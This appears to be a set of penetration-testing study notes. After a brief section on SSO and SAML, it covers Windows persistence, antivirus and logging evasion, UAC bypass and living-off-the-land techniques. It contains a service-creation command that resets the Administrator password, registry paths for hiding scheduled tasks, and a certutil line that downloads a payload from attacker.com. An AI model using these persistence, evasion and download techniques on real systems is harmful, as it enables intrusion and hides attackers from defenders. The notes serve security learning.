# Additions

SSO:

The Single Sign-On mechanism (SINGLE SIGN ON) lets a user authenticate when entering the network, and then freely access all the resources, with no need to authenticate again.

The process is based on authentication protocols like KERBEROS, SAML or OAUTH in cloud environments.

It always includes an initial authentication, receiving a token, and automatically sending that same token to all the relevant services on the network.

SAML:

An XML-based protocol that allows authentication and authorization against a server that provides identities, the IDP. In addition there is a service provider, the SP, which lets users access applications. When a user tries to authenticate, they are redirected between the SP and the IDP. SAML creates a ticket for the user, and when it validates it, it allows access to the services.

Basically, with that same token you can connect to all the services through the SP, while using SSO.

Bypassing network defenses:

Defenses on the HOST:

- AV
- Microsoft Defender
- Host firewall
- logging (sysmon)
- HIDS/HIPS

Signature or anomaly based, secures activities on the endpoint. Detection or Prevention.

- EDR

End Point Solutions Detection and Threat Response.

Defenses on the network:

- FireWall

First checkpoint for all traffic that arrives to and from the network.

- SIEM

Detection of suspicious events by SOC teams.

- IDS/IPS

Detection or Prevention of network anomalies.

LOCAL PERSISTENCE:

Exploiting weak users "who don't look suspicious":

- Raising the privileges of regular users by adding them to strong groups, like admins, or winrm.
- Editing the RID of a weak user by editing the registry SID. Of course, with SYSTEM permissions.

```
HKLM\SAM\SAM\Domains\Account\Users\
```

Backdoor files:

On the desktop, or generally on a computer on the network, files that look like ones people actually use are very handy, so it would be a shame not to try and exploit that.

- Injecting a PAYLOAD into a useful EXE file.
- Creating a useful SHORTCUT that points to an executable, but looks like something legitimate.

![](../../assets/9f472e014d74.png)

- Editing FILE ASSOCIATIONS by editing file settings in the registry.

![](../../assets/d7d3a62c512e.png)

Creating background services

- The SC.EXE tool lets you stop services on an endpoint, which can be exploited by injecting backdoors.

```
sc.exe create SUSservice binPath= "net user Administrator Passwd123" start= auto
```

- Editing existing services

Most important: the PAYLOAD has to run on its own, with high privileges, and be resilient. The most convenient way is to set services to run on STARTUP.

Running SCHEDULED TASKS

- With SCHTASKS you can create scheduled tasks that will run on the computer or across the whole network.
- You can make a task INVISIBLE by deleting the SD, which contains the ACL of which users are allowed to access the task. If it doesn't exist, no user can.

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\
```

STARTUP folder

- Every user has a STARTUP folder that runs the programs in it every time the computer is turned on again.

RUNONCE key

- Forcing a user to run a program through the registry at login; once the computer is shut down and turned on again, the value disappears

```
HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
```

LOGON key

- Same idea

#### 🧪 Introduction to Antivirus

**What it is:**

Antivirus (AV) is software designed to detect, block and remove malicious code from computer systems.

**How it works:**

- Signature-based detection: identifying code by known malware signatures.
- Heuristic analysis: behavioral analysis that tries to guess whether new code is malicious.
- Sandboxing: running the code in a virtual environment to check its behavior.
- Cloud-based detection: sending samples to the company's cloud servers for analysis in real time.

**Why it matters to you:**

To evade it, you have to understand how antivirus thinks and what exactly it detects.

---

#### 🧬 AV Evasion: Shellcode

**What it is:**

Shellcode is a small piece of binary code meant to be run on a system once some code access has been obtained. Antivirus usually detects known shellcode.

**Evasion methods:**

- Encoding: encoding the shellcode in a different way (Base64, XOR, etc.).
- Packing: compressing the shellcode and attaching a stub that runs it at runtime.
- Binders: joining an innocent file with shellcode so the user won't be suspicious.
- Crypters: encrypting the shellcode and adding a decryptor that runs it.

**Why it works:**

AV relies on signatures or suspicious behavior - if you change the look or the behavior of the shellcode, there's a chance it won't be detected.

---

#### 🌀 Obfuscation Principles

**What it is:**

Obfuscation is the process of changing code so that it still does the same thing, but in a way that is hard to understand.

**Methods:**

- Changing variable and function names to random names.
- Inserting unnecessary code or complicated calculations.
- Using dynamic references instead of fixed names.
- Encoding critical strings (like PowerShell commands).

**Advantages:**

- Hard to sign or analyze the code.
- Makes life harder for reverse engineers.

---

#### 🧾 Signature Evasion

**What it is:**

Evading antivirus detection that is based on code signatures.

**How it's done:**

- Structurally changing the code without changing what it does.
- Adding NOPs or irrelevant instructions.
- Using dynamic compilation (Just-In-Time).
- "Splitting" code into small components that connect at runtime.

**Why it works:**

The signature no longer matches your code, even if it does the same thing.

---

#### 🛑 Bypassing UAC

**What it is:**

User Account Control (UAC) prevents code from running with admin privileges without the user's approval.

**Common methods:**

- AutoElevate Binaries: system files that "elevate" themselves automatically.
- COM Hijacking: hijacking COM components that are launched with high privileges.
- DLL Injection into services with privileges.

**Why it matters:**

SYSTEM or admin access lets you do Persistence, Credential Dumping, and run freely.

---

#### 🧪 Runtime Detection Evasion

**What it is:**

Evading detection that happens at runtime (and not on the file itself).

**Techniques:**

- Bypass AMSI: removing or disabling the Antimalware Scan Interface.
- Unhooking: restoring Windows APIs that were hooked by the AV.
- Reflective DLL injection: loading code into memory without touching the disk.

**Why it works:**

Modern AVs run the code and analyze it in real time. Evasion here is critical for quiet operation.

---

#### 🕵️‍♀️ Evading Logging and Monitoring

**What it is:**

Systems like ETW (Event Tracing for Windows) and Sysmon track suspicious activity.

**How to bypass:**

- Patch ETW/AMSI in memory so that events won't be recorded.
- Using DLL files that neutralize logging.
- Sysmon tampering or deleting logs with wevtutil.

**Why it matters:**

Without logs - the analyst has no thread to start investigating you.

---

#### 🛠️ Living Off the Land (LOLBAS)

**What it is:**

Using legitimate tools that are already installed on Windows (like powershell.exe, reg.exe, mshta.exe, certutil.exe) to perform malicious actions.

**Why it's powerful:**

- Doesn't require bringing in malicious files.
- Harder to analyze and detect.
- The tools are signed by Microsoft, so AV doesn't always block them.

**Example:**

```bash
certutil.exe -urlcache -f http://attacker.com/payload.exe payload.exe
```

(Downloads a file from the internet without wget or [curl](../tools/curl.md))
